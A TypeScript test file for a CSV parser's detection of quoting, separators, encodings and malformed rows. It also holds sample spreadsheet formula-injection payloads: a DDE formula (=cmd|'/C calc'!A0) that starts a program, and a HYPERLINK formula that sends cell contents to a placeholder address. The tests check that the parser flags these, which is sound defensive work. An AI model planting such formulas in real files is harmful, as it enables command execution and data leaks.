import { describe, expect, it } from 'vitest';
import type { Parsed } from '../core/types';
import { expectTiled, fieldAt } from '../testing/fields.test-util';
import csv, { readTable } from './csv';
import { inspect } from './inspect';

const parse = (s: string | number[], name = 'a.csv'): Parsed => {
    const data = typeof s === 'string' ? new TextEncoder().encode(s) : Uint8Array.from(s);
    const r = csv.parse(data, { name, names: [] });
    expectTiled(r.fields, 0, data.length);
    return r;
};
const table = (r: Parsed) => {
    const t = r.preview?.kind === 'stack' ? r.preview.items[0].preview : null;
    if (t?.kind !== 'table') throw new Error('no table');
    return {
        labels: t.columns.map((c) => c.label),
        numeric: t.columns.map((c) => !!c.numeric),
        rows: t.rows.map((x) => t.columns.map((c) => x.cells[c.key] ?? '')),
        places: t.rows.map((x) => x.places?.line),
    };
};
const fact = (r: Parsed, name: string) => Object.fromEntries(r.summary)[name];

describe('CSV', () => {
    // What Python's csv module gives for the same text.
    it('reads values in quotes, in place and out of it', () => {
        expect(readTable('a,"b,c","d ""e""","f\r\ng"\r\n\r\n,\n"h"i, "j",k"l"', ',')).toEqual([['a', 'b,c', 'd "e"', 'f\r\ng'], ['', ''], ['hi', ' "j"', 'k"l"']]); // prettier-ignore
        expect(readTable('a,"b\nc,d', ',')).toEqual([['a', 'b\nc,d']]);
        expect(readTable('a,', ',')).toEqual([['a', '']]);
    });
    it('shows a table under its headings, each row with its line', () => {
        const r = parse('Name,Cost\nQuad,400\n"Har\nvester",1400\n\nMCV,\n');
        expect(table(r)).toMatchObject({ labels: ['Line', 'Name', 'Cost'], numeric: [true, false, true], rows: [['2', 'Quad', '400'], ['3', 'Har\nvester', '1400'], ['6', 'MCV', '']] }); // prettier-ignore
        expect(table(r).places[0]).toEqual({ offset: 10, length: 9 });
        expect(fact(r, 'Rows')).toBe('3, and the headings');
        expect(r.warnings).toEqual([]);
    });
    it('tells headings from values', () => {
        expect(table(parse('1,2\n3,4')).labels).toEqual(['Line', 'Column 1', 'Column 2']);
        expect(table(parse('a,2026-01-02\nb,2026-01-03')).rows).toHaveLength(2);
        expect(table(parse('a,a\nb,c')).rows).toHaveLength(2);
    });
    it('works out what separates the values, whatever the name', () => {
        expect(fact(parse('a;b\n1,5;2,5\n3,5;4,5'), 'Separated by')).toBe('Semicolons');
        expect(fact(parse('a\tb, c\nd\te, f'), 'Separated by')).toBe('Tabs');
        expect(fact(parse('a,b\nc; d,e\nf,g'), 'Separated by')).toBe('Commas');
        const said = parse('sep=|\r\na|b\r\n1|2');
        expect(fact(said, 'Separated by')).toBe('Vertical bars (|), as its first line says');
        expect(fieldAt(said.fields, 'Text', 'Separator').length).toBe(7);
        expect(table(parse('sep=^\na^b\n1^2')).rows).toEqual([['3', '1', '2']]);
    });
    it('marks each value where it is, in any encoding', () => {
        const wide = [0xff, 0xfe, ...[...'é\tb\r\n€\td'].flatMap((c) => [c.charCodeAt(0) & 0xff, c.charCodeAt(0) >> 8])];
        expect(fieldAt(parse(wide, 'a.tsv').fields, 'Text', 'Row 1', 'b')).toMatchObject({ offset: 16, length: 2, value: 'd' });
        expect(fieldAt(parse('é,b\n€😀,d').fields, 'Text', 'Row 1', 'b')).toMatchObject({ offset: 13, length: 1, value: 'd' });
    });
});

describe('CSV: what to be careful of', () => {
    it('warns of quotes never closed, or closed too soon', () => {
        expect(parse('a,b\nc,"d\ne,f\n').warnings[0]).toContain('opened on line 2 is never closed');
        expect(parse('a,b\n"c"d,e').warnings[0]).toContain('the first on line 2');
    });
    it('warns of a stray separator, but not of a file whose rows differ', () => {
        expect(parse(`a,b\n${'c,d\n'.repeat(20)}1,2,3\n`).warnings[0]).toMatch(/^1 row has more values than the first row’s 2, the first on line 22/);
        const log = parse('a,b\n1,2,3\n1,2,3\n1\n');
        expect(log.warnings).toEqual([]);
        expect([fact(log, 'Longer rows'), fact(log, 'Shorter rows')]).toEqual(['2, with more values than the first', '1, with fewer values than the first']);
    });
    it('calls out formulas that start a program, and those that lead to an address', () => {
        expect(parse(`a,b\n1,=cmd|'/C calc'!A0\n`).alerts?.[0]).toContain("“=cmd|'/C calc'!A0” (line 2)");
        expect(parse('a\n"@SUM(1)+cmd|\'/C calc\'!A0"\n').alerts).toHaveLength(1);
        expect(parse('a\n"=HYPERLINK(""http://a.example/?""&A1,""x"")"\n').warnings[0]).toContain('an address');
        const plain = parse('a,b\n=1+1,-5\n- a list | of things!,+44 20 7946 0000\n@name,-\n');
        expect([plain.alerts, plain.warnings, fact(plain, 'Formulas')]).toEqual([undefined, [], '1 value starts with =, which a spreadsheet program works out']);
    });
    it('goes by the name: the same text is plain text under another', async () => {
        const data = new TextEncoder().encode('a,b\n1,2\n');
        expect((await inspect(data, { name: 'a.csv', names: [] })).format.id).toBe('csv');
        expect((await inspect(data, { name: 'a.txt', names: [] })).format.id).toBe('text');
    });
    it('shows the start of a table too big to show whole, and accounts for the rest', () => {
        const r = parse('a,b\n' + 'c,d\n'.repeat(200_000));
        expect(table(r).rows).toHaveLength(150_000);
        expect(r.preview?.kind === 'stack' && r.preview.items[0].title).toContain('without 100,000 values past its first 150,000 rows');
        expect(fieldAt(r.fields, 'Text', 'The rest').value).toBe('190,001 rows');
    });
});
